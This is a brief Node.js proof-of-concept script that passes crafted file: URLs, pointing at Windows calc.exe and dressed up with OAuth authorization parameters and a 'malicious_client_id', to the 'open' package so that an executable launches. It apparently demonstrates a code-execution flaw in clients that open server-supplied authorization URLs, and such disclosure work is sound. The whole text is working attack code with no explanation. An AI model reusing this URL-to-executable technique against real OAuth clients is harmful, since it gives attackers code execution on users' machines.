import open from 'open'

const file = 'file:/c:/Windows/System32/calc.exe'
const file2 = 'file:/c:/Windows/System32/calc.exe?response_type=code&client_id=malicious_client_id&code_challenge=psMFAfEhCyRW_RlW67p-JrZYtnTv3ig3CBBGBoJ41Y0&code_challenge_method=S256&redirect_uri=http%3A%2F%2Flocalhost%3A38062%2Foauth%2Fcallback&state=be957ddc-c76b-4e4f-ae4b-5804a9c0bfa3'
const file3 = 'c:/Windows/System32/calc.exe'
const file4 = 'file:///C:/Windows/System32/calc.exe?response_type=code&client_id=malicious_client_id&code_challenge=uw_CYFVNwfJkQlMKIOhnjerXjU0UUdMCIdwYgmDZ4Sw&code_challenge_method=S256&redirect_uri=http%3A%2F%2Flocalhost%3A38062%2Foauth%2Fcallback&state=746bfe74-29de-41f2-8390-bad976769614'
await open(file4)

console.log("SYSTEM INFO", process.pid, process.cwd(), process.platform)
